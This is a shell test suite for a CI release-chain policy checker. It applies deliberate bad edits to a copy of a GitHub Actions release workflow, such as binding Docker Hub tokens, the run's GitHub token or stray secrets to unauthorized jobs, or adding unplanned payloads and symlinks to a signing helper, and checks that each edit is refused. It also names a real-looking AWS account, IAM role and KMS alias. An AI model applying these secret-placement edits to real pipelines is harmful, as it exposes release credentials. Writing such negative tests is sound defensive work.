# ONE closed list: in release.yml job release (contents/packages write): (1) DOCKERHUB_USERNAME and (2) DOCKERHUB_TOKEN -> release-publish.sh and release-sign.sh, (3) GH_TOKEN (the run's own) -> release-publish.sh,
# release-sign.sh and release-assets.sh (release-postverify.sh holds no token), all through bin/witnessed.sh. The sign jobs hold no row at all: no secret, no GH_TOKEN, no DOCKERHUB_*,
# and exactly contents read and id-token write (REQ-REL-011-AC3, REQ-CHAIN-007-AC18). Every other name, place or script is refused.
jrepl() { python3 -c 'import re,sys;p,j,a,b=sys.argv[1:5];a=a.replace("\\n","\n");b=b.replace("\\n","\n");s=open(p).read();m=re.search(r"\n  "+re.escape(j)+r":\n(?:(?!  \S).*\n)*",s);assert m,"jrepl: no job "+j;seg=m.group(0);assert a in seg,"jrepl: not found in "+j+": "+a;open(p,"w").write(s[:m.start()]+seg.replace(a,b,1)+s[m.end():])' "$@"; }
repl() { python3 -c 'import sys;p,a,b=sys.argv[1:4];a=a.replace("\\n","\n");t=open(p).read();assert a in t,"not found: "+a;open(p,"w").write(t.replace(a,b.replace("\\n","\n"),1))' "$@"; }
probe sec_release_extra "stored secret outside the named env entries" "a stored secret (secrets.X_KEY) in a step env of an added job of release.yml" "printf '  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - name: x\n        env:\n          X_KEY: \${{ secrets.X_KEY }}\n        run: bash bin/install-scanner.sh cosign\n' >> .github/workflows/release.yml"
probe gh_build_other "GH_TOKEN is allowed only" "the run's token on a Build step" \
  "repl .github/workflows/release.yml '      - name: install Witness (pinned by checksum)\n        run: bash bin/install-scanner.sh witness' '      - name: install Witness (pinned by checksum)\n        env:\n          GH_TOKEN: \${{ github.token }}\n        run: bash bin/install-scanner.sh witness'"
probe gh_check "GH_TOKEN is allowed only" "the run's token in Check" \
  "repl .github/workflows/release.yml '      - name: install govulncheck from its build job (its download was digest-checked)\n        run: bash bin/unpack-govulncheck.sh' '      - name: install govulncheck from its build job (its download was digest-checked)\n        env:\n          GH_TOKEN: \${{ github.token }}\n        run: bash bin/unpack-govulncheck.sh'"
probe perm_gh_release "must hold exactly the permissions" "the run's token with another permission (attestations: write) in Release" \
  "repl .github/workflows/release.yml '      contents: write\n      packages: write\n    steps:' '      contents: write\n      packages: write\n      attestations: write\n    steps:'"
probe sixth_name "not in the closed secret list" "a sixth secret name (FIFTH_KEY) in a Release step" \
  "repl .github/workflows/release.yml '      - name: release-publish under Witness\n        env:\n' '      - name: release-publish under Witness\n        env:\n          FIFTH_KEY: \${{ secrets.FIFTH_KEY }}\n'"
probe apk_wrong_step "not in the closed secret list" "a secret that no row names on the verify step" \
  "repl .github/workflows/release.yml '      - name: release-verify under Witness (a throwaway key, no identity token)\n' '      - name: release-verify under Witness (a throwaway key, no identity token)\n        env:\n          OTHER_KEY: \${{ secrets.OTHER_KEY }}\n'"
probe token_unlisted_script "not in the closed secret list" "DOCKERHUB_TOKEN bound to release-apks.sh (an unlisted script)" \
  "python3 -c 'import json;p=\".github/policy/chain-scripts.json\";d=json.load(open(p));d[\"ambient_env\"].append({\"name\":\"DOCKERHUB_TOKEN\",\"script\":\"bin/release-apks.sh\",\"why\":\"x\",\"file\":\".github/workflows/release.yml\",\"job\":\"release\"});[r.__setitem__(\"reads_env\",[\"RELEASE_KMS_KEY_REF\",\"DOCKERHUB_TOKEN\"]) for r in d[\"scripts\"] if r[\"path\"]==\"bin/release-apks.sh\"];json.dump(d,open(p,\"w\"))'"
probe name_twice "listed twice" "the same name listed twice at one place" \
  "python3 -c 'import json;p=\".github/policy/chain-scripts.json\";d=json.load(open(p));e=[x for x in d[\"ambient_env\"] if x[\"name\"]==\"GH_TOKEN\" and x[\"script\"]==\"bin/release-assets.sh\"][0];d[\"ambient_env\"].append(dict(e));json.dump(d,open(p,\"w\"))'"
probe sixth_row "not in the closed secret list" "a sixth row: SIXTH_SECRET bound to release-sign.sh in Release" \
  "python3 -c 'import json;p=\".github/policy/chain-scripts.json\";d=json.load(open(p));d[\"ambient_env\"].append({\"name\":\"SIXTH_SECRET\",\"script\":\"bin/release-sign.sh\",\"why\":\"x\",\"file\":\".github/workflows/release.yml\",\"job\":\"release\"});json.dump(d,open(p,\"w\"))'"
probe value_glued "must be exactly" "DOCKERHUB_TOKEN with a glued value" \
  "repl .github/workflows/release.yml 'DOCKERHUB_TOKEN: \${{ secrets.DOCKERHUB_TOKEN }}' 'DOCKERHUB_TOKEN: \${{ secrets.DOCKERHUB_TOKEN }}x'"
probe value_swapped "must be exactly" "DOCKERHUB_USERNAME given the token's secret" \
  "repl .github/workflows/release.yml 'DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}' 'DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_TOKEN }}'"
# jobenv FILE JOB TEXT: puts TEXT (a job-level env block, \n for newlines) before the steps of job JOB in the copy
jobenv() { python3 -c 'import re,sys;p,j,t=sys.argv[1:4];s=open(p).read();n=re.sub(r"(\n  "+re.escape(j)+r":\n(?:(?!  \S).*\n)*?)(    steps:)",lambda m:m.group(1)+t.replace("\\n","\n")+m.group(2),s,count=1);assert n!=s,"jobenv: no change";open(p,"w").write(n)' "$@"; }
# jrepl FILE JOB OLD NEW: replaces the first OLD inside job JOB only (the four sign jobs carry the same lines)
# jstep FILE JOB TEXT: puts TEXT (a step block, \n for newlines) as the first step of job JOB in the copy
jstep() { python3 -c 'import re,sys;p,j,t=sys.argv[1:4];s=open(p).read();n=re.sub(r"(\n  "+re.escape(j)+r":\n(?:(?!  \S).*\n)*?    steps:\n)",lambda m:m.group(1)+t.replace("\\n","\n"),s,count=1);assert n!=s,"jstep: no change";open(p,"w").write(n)' "$@"; }
# wfenv FILE TEXT: puts TEXT (a top-level block) before the top-level permissions: of FILE
wfenv() { python3 -c 'import re,sys;p,t=sys.argv[1:3];s=open(p).read();n=re.sub(r"^permissions:",lambda m:t.replace("\\n","\n")+"permissions:",s,count=1,flags=re.M);assert n!=s,"wfenv: no change";open(p,"w").write(n)' "$@"; }
REL=.github/workflows/release.yml
# the sign jobs hold no row (REQ-REL-011-AC3 (a), REQ-CHAIN-007-AC2, AC18): the run's token, either registry credential, any other stored secret and packages write are each refused in it
probe sg_gh_token "GH_TOKEN is allowed only" "the run's token (GH_TOKEN) in a step of sign-check: it holds no secret row" \
  "jstep $REL sign-check '      - name: x\n        env:\n          GH_TOKEN: \${{ github.token }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe sg_hub_user "in the named step of the release job" "DOCKERHUB_USERNAME in a step of sign-check: the registry credentials are the release job's alone" \
  "jstep $REL sign-check '      - name: x\n        env:\n          DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe sg_hub_token "in the named step of the release job" "DOCKERHUB_TOKEN in a step of sign-check: the registry credentials are the release job's alone" \
  "jstep $REL sign-check '      - name: x\n        env:\n          DOCKERHUB_TOKEN: \${{ secrets.DOCKERHUB_TOKEN }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe sg_any_secret "stored secret outside the named env entries" "a stored secret of another name in a step of sign-check" \
  "jstep $REL sign-check '      - name: x\n        env:\n          X_KEY: \${{ secrets.X_KEY }}\n        run: bash bin/install-scanner.sh cosign\n'"
# the one more place (REQ-REL-017-AC18, REQ-CHAIN-007-AC18): job scan holds DOCKERHUB_USERNAME and DOCKERHUB_SCOUT_TOKEN in its one Docker Hub login step and nothing else; no other job gains them
probe scout_token_sign_check "in the named step of the release job" "DOCKERHUB_SCOUT_TOKEN in a step of sign-check: the Scout token is the job scan's alone" \
  "jstep $REL sign-check '      - name: x\n        env:\n          DOCKERHUB_SCOUT_TOKEN: \${{ secrets.DOCKERHUB_SCOUT_TOKEN }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scout_token_release "in the named step of the release job" "DOCKERHUB_SCOUT_TOKEN in a step of the release job" \
  "jstep $REL release '      - name: x\n        env:\n          DOCKERHUB_SCOUT_TOKEN: \${{ secrets.DOCKERHUB_SCOUT_TOKEN }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scout_user_build_assemble "in the named step of the release job" "DOCKERHUB_USERNAME in a step of build-assemble: another job than release and scan" \
  "jstep $REL build-assemble '      - name: x\n        env:\n          DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scan_hub_token "in the named step of the release job" "DOCKERHUB_TOKEN (the publish credential) in a step of scan" \
  "jstep $REL scan '      - name: x\n        env:\n          DOCKERHUB_TOKEN: \${{ secrets.DOCKERHUB_TOKEN }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scan_other_secret "is not in the closed env_names list" "a stored secret of another name (X_KEY) in a step of scan" \
  "jstep $REL scan '      - name: x\n        env:\n          X_KEY: \${{ secrets.X_KEY }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scan_second_login "is allowed in job scan only" "DOCKERHUB_SCOUT_TOKEN and DOCKERHUB_USERNAME in a second step of scan" \
  "jstep $REL scan '      - name: x\n        env:\n          DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}\n          DOCKERHUB_SCOUT_TOKEN: \${{ secrets.DOCKERHUB_SCOUT_TOKEN }}\n        run: docker login docker.io --password-stdin\n'"
probe scan_hub_step_other_run "is allowed in job scan only" "the two scan names in a step of scan that runs no docker login" \
  "jstep $REL scan '      - name: x\n        env:\n          DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}\n          DOCKERHUB_SCOUT_TOKEN: \${{ secrets.DOCKERHUB_SCOUT_TOKEN }}\n        run: bash bin/install-scanner.sh cosign\n'"
probe scan_hub_step_extra_env "is allowed in job scan only" "the two scan names beside a third env entry in a step of scan" \
  "jstep $REL scan '      - name: x\n        env:\n          DOCKERHUB_USERNAME: \${{ secrets.DOCKERHUB_USERNAME }}\n          DOCKERHUB_SCOUT_TOKEN: \${{ secrets.DOCKERHUB_SCOUT_TOKEN }}\n          X_KEY: \${{ secrets.X_KEY }}\n        run: docker login docker.io --password-stdin\n'"
probe scan_direct_signer "signs" "a direct provenance signer call (cosign attest) added to a step of scan: the stage grammar no longer visits scan, the direct signer-call scan still does" \
  "jstep $REL scan '      - name: x\n        run: cosign attest --yes --type slsaprovenance1 --predicate p.json \"\$IMG\"\n'"
probe secret_in_if "stored secret outside" "a stored secret read in a step condition of Release" \
  "repl .github/workflows/release.yml '      - name: release-publish under Witness\n' '      - name: release-publish under Witness\n        if: \${{ secrets.DOCKERHUB_TOKEN != \"\" }}\n'"
rowruns() { python3 -c 'import json,sys; p=".github/policy/chain-scripts.json"; d=json.load(open(p))
for r in d["scripts"]:
    if r["path"] == sys.argv[1]: r["runs"] = r["runs"] + [x for x in sys.argv[2:] if x not in r["runs"]]
json.dump(d, open(p,"w"), indent=1)' "$@"; }
# ---- the sign jobs' federation env (REQ-CHAIN-001-AC1 job keys, REQ-CHAIN-001-AC9): in release.yml the two jobs sign and sign-check, and no other job of any
# workflow file, carry a job-level env of exactly three non-secret literals (AWS_ROLE_ARN, AWS_REGION, RELEASE_KMS_KEY_REF); no step of them repeats the literals; the release job and every
# other job hold none; workflow-level env stays refused.
okprobe() {  # okprobe NAME LABEL EDIT(shell, run in the copy): a copy of the real tree with ONE change the tree judge must pass
  local d out rc=0; d=$(tracked_copy "okprobe-$1")
  ( cd "$d" && eval "$3" ) || echo "okprobe $1: the edit did not apply"
  out=$(judge tree "$d") || rc=$?
  if [ "$rc" = 0 ]; then pass=$((pass + 1)); echo "ok   real-tree control: $2 passes"
  else failn=$((failn + 1)); echo "FAIL real-tree control refused $2: rc=$rc ${out:0:300}"; fi; }
FED3='      AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n      AWS_REGION: us-east-1\n      RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n'
ROLE_LINE='      AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n'
REGION_LINE='      AWS_REGION: us-east-1\n'
KEY_LINE='      RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n'
# 1. each sign job carries that env: the real tree passes (the real-tree case above), and so does the same three keys in another order
for sj in sign sign-check; do
  okprobe "pje_order_$sj" "the $sj job's three federation entries in another order" "jrepl $REL $sj '$ROLE_LINE$REGION_LINE$KEY_LINE' '$KEY_LINE$REGION_LINE$ROLE_LINE'"
  probe "pje_noenv_$sj" "env" "the $sj job without the env (all three entries gone)" "jrepl $REL $sj '    env:\n$FED3' ''"
  probe "pje_fourth_$sj" "env" "a fourth key in the $sj job env" "jrepl $REL $sj '$KEY_LINE' '$KEY_LINE      GH_TOKEN: x\n'"
  probe "pje_role_name_$sj" "env" "the $sj job env whose role is another role's" "jrepl $REL $sj 'role/fosterstack-cache-release-signing' 'role/other'"
  probe "pje_region_$sj" "env" "the $sj job env whose region differs" "jrepl $REL $sj 'AWS_REGION: us-east-1' 'AWS_REGION: eu-west-1'"
  probe "pje_step_role_$sj" "AWS_ROLE_ARN" "a step of $sj that repeats AWS_ROLE_ARN as step env" \
    "jstep $REL $sj '      - name: repeat\n        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: echo x\n'"
  probe "pje_step_region_$sj" "AWS_REGION" "a step of $sj that repeats AWS_REGION as step env" \
    "jstep $REL $sj '      - name: repeat\n        env:\n          AWS_REGION: us-east-1\n        run: echo x\n'"
  probe "pje_step_key_$sj" "RELEASE_KMS_KEY_REF" "a step of $sj that repeats RELEASE_KMS_KEY_REF as step env" \
    "jstep $REL $sj '      - name: repeat\n        env:\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: echo x\n'"
done
for sj in sign sign-check; do
  probe "pje_no_role_$sj" "env" "the $sj job env without AWS_ROLE_ARN" "jrepl $REL $sj '$ROLE_LINE' ''"
  probe "pje_no_region_$sj" "env" "the $sj job env without AWS_REGION" "jrepl $REL $sj '$REGION_LINE' ''"
  probe "pje_no_key_$sj" "env" "the $sj job env without RELEASE_KMS_KEY_REF" "jrepl $REL $sj '$KEY_LINE' ''"
  probe "pje_fourth_tok_$sj" "env" "a fourth key in the $sj job env that takes the run's token" "jrepl $REL $sj '$KEY_LINE' '$KEY_LINE      GH_TOKEN: \${{ github.token }}\n'"
  probe "pje_role_acct_$sj" "env" "the $sj job env whose role is another account's" "jrepl $REL $sj 'arn:aws:iam::821302803867:role/' 'arn:aws:iam::111111111111:role/'"
  probe "pje_keyref_$sj" "env" "the $sj job env whose key reference differs" "jrepl $REL $sj 'awskms:///alias/fosterstack-release-signing' 'awskms:///alias/other'"
  probe "pje_expr_region_$sj" "env" "the $sj job env whose region is an expression" "jrepl $REL $sj 'AWS_REGION: us-east-1' 'AWS_REGION: \${{ inputs.region }}'"
  probe "pje_secret_role_$sj" "env" "the $sj job env whose role is a secret lookup" "jrepl $REL $sj 'AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing' 'AWS_ROLE_ARN: \${{ secrets.AWS_ROLE_ARN }}'"
  probe "pje_var_key_$sj" "env" "the $sj job env whose key reference is a variable lookup" "jrepl $REL $sj 'RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing' 'RELEASE_KMS_KEY_REF: \${{ vars.RELEASE_KMS_KEY_REF }}'"
  probe "pje_empty_val_$sj" "env" "the $sj job env whose region is empty" "jrepl $REL $sj 'AWS_REGION: us-east-1' 'AWS_REGION: \"\"'"
done
# 2. any job env on any other job of release.yml, the release job included, is refused (job key env not allowed there), even the three federation entries
for oj in build-apk build-assemble rebuild-apk rebuild-assemble check-govulncheck check release-verify release; do
  probe "pje_other_$oj" "job key" "a job env on the $oj job of release.yml" "jobenv $REL $oj '    env:\n      X1: y\n'"
  probe "pje_other_fed_$oj" "job key" "the three federation entries as the job env of the $oj job of release.yml" "jobenv $REL $oj '    env:\n$FED3'"
done
# 3. workflow-level env stays refused
probe pje_wf_release "env" "a workflow-level env in release.yml" "wfenv $REL 'env:\n  X1: y\n'"
probe pje_wf_release_fed "env" "the three federation entries as a workflow-level env of release.yml" "wfenv $REL 'env:\n  AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n  AWS_REGION: us-east-1\n  RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n'"

# ---- Codex A r2 blocker 4 / r3 F4 (advisor): NO actions/setup-go anywhere; Go comes from the checksum-pinned `bash bin/install-scanner.sh go` line -------------
# release.yml is the one file that holds the jobs that build: no job of it uses actions/setup-go, and the jobs that need Go (build-apk, rebuild-apk, check-govulncheck, check)
# install it with the pinned installer line, as one step of their own
cat > "$work/setupgo.py" <<'PY'
import copy, os, sys, yaml
root = os.environ["CHAIN_ROOT"]
GO = "actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e # v7.0.0"      # the digest an earlier round allowed: now refused like any other action
NEED_GO = ("build-apk", "rebuild-apk", "check-govulncheck", "check")
def load(): return yaml.load(open(os.path.join(root, ".github/workflows/release.yml")).read(), Loader=yaml.BaseLoader)
def findings(d):
    bad = []
    jobs = d.get("jobs") or {}
    for jn, j in jobs.items():
        for st in j.get("steps") or []:
            if "setup-go" in str(st.get("uses")): bad.append("job %s uses %s" % (jn, str(st["uses"]).split(" #")[0]))
        if "setup-go" in str(j.get("uses")): bad.append("job %s calls %s" % (jn, j["uses"]))
    for jn in NEED_GO:
        runs = [str(st.get("run", "")).strip() for st in (jobs.get(jn) or {}).get("steps") or []]
        if runs.count("bash bin/install-scanner.sh go") != 1: bad.append("job %s has not exactly one pinned installer line for Go" % jn)
    return bad
def mut(edit):
    d = copy.deepcopy(load()); edit(d); return findings(d)
def step(**kw): return dict({"uses": GO, "with": {"go-version-file": "go.mod", "cache": "false"}}, **kw)
out = []
def case(label, want_bad, got): out.append((label, bool(got) == want_bad, got[:1]))
case("the real release.yml: no job uses setup-go and each job that needs Go has its one pinned installer line", False, findings(load()))
for jn in NEED_GO + ("sign", "release", "live-test-release"):
    case("the exact step the earlier round allowed (pinned digest, go-version-file go.mod, cache false) added to job %s is refused" % jn, True, mut(lambda d: d["jobs"][jn]["steps"].insert(1, step())))
case("a floating tag is refused", True, mut(lambda d: d["jobs"]["build-apk"]["steps"].insert(1, {"uses": "actions/setup-go@v7"})))
case("setup-go with another digest is refused", True, mut(lambda d: d["jobs"]["check"]["steps"].insert(1, {"uses": "actions/setup-go@" + "1" * 40 + " # v7.0.0"})))
case("setup-go called as a job-level reusable workflow is refused", True, mut(lambda d: d["jobs"]["compare"].update({"uses": "actions/setup-go@v7"})))
case("a Go job whose pinned installer line is gone is refused", True, mut(lambda d: d["jobs"]["build-apk"].update({"steps": [x for x in d["jobs"]["build-apk"]["steps"] if str(x.get("run", "")).strip() != "bash bin/install-scanner.sh go"]})))
case("a Go job with the installer line twice is refused", True, mut(lambda d: d["jobs"]["check"]["steps"].insert(1, {"run": "bash bin/install-scanner.sh go"})))
for label, ok_, got in out:
    print(("ok   " if ok_ else "FAIL ") + "AC4/Go " + label + ("" if ok_ else " -> %r" % got))
PY
while IFS= read -r l; do
  case "$l" in ok*) pass=$((pass + 1)); echo "$l";; *) failn=$((failn + 1)); echo "$l";; esac
done < <(python3 "$work/setupgo.py" 2>&1)

# ---- cache#853 (handoff 0713 P3): the release signing role is assumed by ONE pinned action step in Release's job, and the key reference is one literal in release-sign's step env -------

# ---- Codex A r4 #2 / B F1: the judge prints its findings as structured ids, one for one with its own list (CHAIN_FINDINGS=1; stderr; output only) ----------------
fj="$work/fj"; mkdir -p "$fj"
d=$(tracked_copy fjson); printf 'cosign attest --type slsaprovenance x\n' > "$d/bin/fj-signer.sh"; ( cd "$d" && git add -A 2> /dev/null || true )
# the copy must be red by its OWN doing (it was red only because the real tree had an open finding, KR-SIGN-1): drop a listed script's row
( cd "$d" && python3 -c 'import json; p=".github/policy/chain-scripts.json"; d=json.load(open(p)); d["scripts"]=[r for r in d["scripts"] if r["path"]!="bin/vendor-provenance.py"]; json.dump(d, open(p,"w"), indent=1)' )
rc=0; CHAIN_FINDINGS=1 python3 "$work/judge.py" tree "$d" > "$fj/out.txt" 2> "$fj/err.txt" || rc=$?
rcp=0
python3 - "$fj/out.txt" "$fj/err.txt" "$rc" <<'PY' || rcp=$?
import json, sys
out = open(sys.argv[1]).read().rstrip("\n"); lines = [l for l in open(sys.argv[2]).read().split("\n") if l.startswith("FINDINGS-JSON ")]
assert sys.argv[3] == "1" and len(lines) == 1, (sys.argv[3], len(lines))
ids = json.loads(lines[0][len("FINDINGS-JSON "):])
assert isinstance(ids, list) and ids and all(isinstance(x, str) for x in ids)
assert "; ".join(ids) == out, "printed list and ids differ"
PY
if [ "$rcp" = 0 ]; then pass=$((pass + 1)); echo "ok   findings ids: the FINDINGS-JSON line is the judge's own findings, one for one with the printed list (rc 1, none dropped, none added, same order)"
else failn=$((failn + 1)); echo "FAIL findings ids: the printed structured ids differ from the judge's list"; fi
rc=0; env -u CHAIN_FINDINGS python3 "$work/judge.py" tree "$d" > /dev/null 2> "$fj/err2.txt" || rc=$?
if ! grep -q 'FINDINGS-JSON' "$fj/err2.txt"; then pass=$((pass + 1)); echo "ok   findings ids: nothing is printed unless CHAIN_FINDINGS=1 (no change to the judge's existing output)"; else failn=$((failn + 1)); echo "FAIL findings ids: printed without CHAIN_FINDINGS=1"; fi

# ---- advisor ruling (finding 5): no file of the HOST may change a verdict ------------------------------------------------------------------------------
# "an absolute command word is judged by the rule alone (refused unless listed), never by os.path.isfile/exists against the host": the same listed script is judged
# with no file at the absolute path, and again with an executable file with a shebang there (and with a plain file): the three outputs must be the same text.
hostjudge() { # hostjudge LABEL 'script line using $ABS' : the verdict does not depend on a host file at $ABS
  local label=$1 line=$2 d abs o1 o2 o3 rc1=0 rc2=0 rc3=0
  abs="$work/hostfile-$RANDOM/tool"
  d=$(cfix "hj_$RANDOM" "${line//\$ABS/$abs}")
  o1=$(judge tree "$d" 2>&1) || rc1=$?
  mkdir -p "$(dirname "$abs")"; printf '#!/usr/bin/env bash\necho x\n' > "$abs"; chmod 755 "$abs"
  o2=$(judge tree "$d" 2>&1) || rc2=$?
  chmod 644 "$abs"; printf 'plain text\n' > "$abs"
  o3=$(judge tree "$d" 2>&1) || rc3=$?
  rm -rf "$(dirname "$abs")"
  if [ "$rc1" = 70 ] || [ "$rc2" = 70 ] || [ "$rc3" = 70 ]; then failn=$((failn + 1)); echo "FAIL host independence: $label: the persistent judge is gone"
  elif [ "$rc1" = "$rc2" ] && [ "$rc1" = "$rc3" ] && [ "$o1" = "$o2" ] && [ "$o1" = "$o3" ]; then pass=$((pass + 1)); echo "ok   host independence: $label (same verdict with no file, an executable file and a plain file at the absolute path)"
  else failn=$((failn + 1)); echo "FAIL host independence: $label -> rc $rc1/$rc2/$rc3; without: ${o1:0:200} | with an executable: ${o2:0:200}"; fi
}
hostjudge "an absolute command word" '$ABS arg'
hostjudge "an absolute command word as the second command" 'echo a
$ABS --flag x'
hostjudge "an absolute path as an argument of a listed tool" 'cat $ABS'
hostjudge "an absolute path after an interpreter" 'python3 $ABS'
hostjudge "an absolute path inside an assignment" 'x=$ABS'

# ---- F4 (cache#586 round 1): witness-sign-staged.sh signs exactly the list the records step printed, and refuses anything else ----
# A stub verifier (it holds the one signing function, sign-record) records what it is asked to sign; a stub token fetcher stands in for the network.
wsdir="$work/wsst"; mkdir -p "$wsdir"
ws_tree() { # NAME -> a fresh tree with the helper, stubs and a two-record staged set; prints the path
  local t="$wsdir/$1"; mkdir -p "$t/bin" "$t/staged/witness-build" "$t/staged/witness-apk-ubuntu-24.04"
  cp "$root/bin/witness-sign-staged.sh" "$root/bin/with-aws-token.sh" "$t/bin/"
  echo "echo '{\"value\":\"tok\"}'" > "$t/bin/loopback-get.sh"
  cat > "$t/bin/chain-verify.py" <<'PYSTUB'
import os, sys
a = sys.argv[1:]
if a[:1] == ["sign-record"]:      # the one signing function: log the payload it is handed and write the record like it does
    open(os.environ["WS_LOG"], "a").write(a[a.index("--payload") + 1] + "\n")
    o = a[a.index("--out") + 1]
    os.makedirs(os.path.dirname(o), exist_ok=True)
    open(o, "w").write("signed\n")
if a[:2] == ["policy", "make"]:
    open(a[a.index("--out") + 1], "w").write("{}")
# the self-check: log the record it is handed; a file named verify-fails makes it refuse
if a[:1] == ["verify"]:
    open(os.environ["WS_LOG"] + ".verify", "a").write(a[a.index("--record") + 1] + "\n")
    sys.exit(1 if os.path.exists("verify-fails") else 0)
PYSTUB
  echo '{}' > "$t/staged/witness-build/build-collection.payload"; echo '{}' > "$t/staged/witness-build/digests.json"
  echo '{}' > "$t/staged/witness-apk-ubuntu-24.04/apk-collection.payload"
  printf 'staged/witness-build/build-collection.payload\tsigned/witness-build/build-collection.json\nstaged/witness-apk-ubuntu-24.04/apk-collection.payload\tsigned/witness-apk-ubuntu-24.04/apk-collection.json\n' > "$t/staged/plan.txt"
  mkdir -p "$t/.github/policy"; echo '{}' > "$t/.github/policy/release-policy.template.json"
  echo "$t"
}
ws_run() { # TREE -> exit code; the signed list lands in TREE/log
  mkdir -p "$1/rt"
  ( cd "$1" && rm -f log log.verify && env -i PATH="$PATH" WS_LOG="$1/log" GITHUB_REF=refs/tags/v0.3.0-rc1 \
      ACTIONS_ID_TOKEN_REQUEST_TOKEN=t ACTIONS_ID_TOKEN_REQUEST_URL=http://x/?a=b RUNNER_TEMP="$1/rt" \
      AWS_ROLE_ARN=arn:aws:iam::111122223333:role/release-signing AWS_REGION=us-east-1 \
      RELEASE_KMS_KEY_REF=awskms:///alias/fosterstack-release-signing \
      bash bin/witness-sign-staged.sh staged signed ) > "$1/out" 2>&1
}
wsok() { # LABEL TREE: signs exactly the two planned payloads
  local rc=0; ws_run "$2" || rc=$?
  local want_log="staged/witness-apk-ubuntu-24.04/apk-collection.payload "
  want_log+="staged/witness-build/build-collection.payload "
  local want_ver="signed/witness-apk-ubuntu-24.04/apk-collection.json "
  want_ver+="signed/witness-build/build-collection.json "
  if [ "$rc" = 0 ] \
     && [ "$(sort "$2/log" | tr '\n' ' ')" = "$want_log" ] \
     && [ "$(sort "$2/log.verify" | tr '\n' ' ')" = "$want_ver" ] \
     && [ -f "$2/signed/witness-build/digests.json" ]; then
    pass=$((pass + 1)); echo "ok   $1"
  else failn=$((failn + 1)); echo "FAIL $1 -> rc=$rc signed=[$(cat "$2/log" 2>/dev/null | tr '\n' ' ')] $(head -c 300 "$2/out")"; fi
}
wsno() { # LABEL TREE: refused (non-zero) and the fake witness was never asked to sign anything
  local rc=0; ws_run "$2" || rc=$?
  if [ "$rc" != 0 ] && [ ! -s "$2/log" ]; then pass=$((pass + 1)); echo "ok   $1 (refused: $(head -c 120 "$2/out" | tr '\n' ' '))"
  else failn=$((failn + 1)); echo "FAIL $1 -> rc=$rc signed=[$(cat "$2/log" 2>/dev/null | tr '\n' ' ')]"; fi
}
t=$(ws_tree good)
wsok "F4 the helper signs exactly the planned payloads, copies the data files and verifies each signed record once" "$t"
t=$(ws_tree verifyfail); touch "$t/verify-fails"; rc=0; ws_run "$t" || rc=$?
if [ "$rc" != 0 ] && [ "$(wc -l < "$t/log")" = 1 ] && [ "$(wc -l < "$t/log.verify")" = 1 ]; then
  pass=$((pass + 1))
  echo "ok   F4 a failed verify stops the helper: non-zero exit, no record signed after it"
else
  failn=$((failn + 1))
  echo "FAIL F4 a failed verify did not stop the helper: rc=$rc signed=[$(tr '\n' ' ' < "$t/log")]" \
    "verified=[$(tr '\n' ' ' < "$t/log.verify")]"
fi
t=$(ws_tree extra); echo '{}' > "$t/staged/witness-build/evil-collection.payload"; wsno "F4 a staged payload that is not on the plan is refused before any signing" "$t"
t=$(ws_tree emptydir); mkdir -p "$t/staged/witness-evil"; wsno "F4 an unplanned EMPTY record directory is refused" "$t"
t=$(ws_tree hiddenroot); echo x > "$t/staged/.hidden"; wsno "F4 a hidden entry in the staged root is refused" "$t"
t=$(ws_tree hiddendir); echo x > "$t/staged/witness-build/.hidden"; wsno "F4 a hidden entry inside a planned record directory is refused" "$t"
t=$(ws_tree extradir); mkdir -p "$t/staged/witness-evil"; echo '{}' > "$t/staged/witness-evil/build-collection.payload"; wsno "F4 an unplanned record directory is refused" "$t"
t=$(ws_tree missing); rm "$t/staged/witness-apk-ubuntu-24.04/apk-collection.payload"; wsno "F4 a planned payload the staged tree lacks is refused" "$t"
t=$(ws_tree planextra); printf 'staged/witness-evil/build-collection.payload\tsigned/witness-evil/build-collection.json\n' >> "$t/staged/plan.txt"; wsno "F4 a plan line for a payload that is not staged is refused" "$t"
t=$(ws_tree badfinal); printf 'staged/witness-build/build-collection.payload\tsigned/elsewhere/build-collection.json\nstaged/witness-apk-ubuntu-24.04/apk-collection.payload\tsigned/witness-apk-ubuntu-24.04/apk-collection.json\n' > "$t/staged/plan.txt"; wsno "F4 a plan line whose signed path is not the fixed one is refused" "$t"
t=$(ws_tree dup); cat "$t/staged/plan.txt" "$t/staged/plan.txt" > "$t/plan2" && mv "$t/plan2" "$t/staged/plan.txt"; wsno "F4 a payload listed twice is refused" "$t"
t=$(ws_tree empty); : > "$t/staged/plan.txt"; wsno "F4 an empty plan signs nothing and refuses" "$t"
t=$(ws_tree link); rm "$t/staged/witness-build/build-collection.payload"; echo x > "$t/real-target"; ln -s "$t/real-target" "$t/staged/witness-build/build-collection.payload"; wsno "F4 a symlink payload is refused" "$t"
t=$(ws_tree stray); echo x > "$t/staged/stray.txt"; wsno "F4 a stray file in the staged root is refused" "$t"
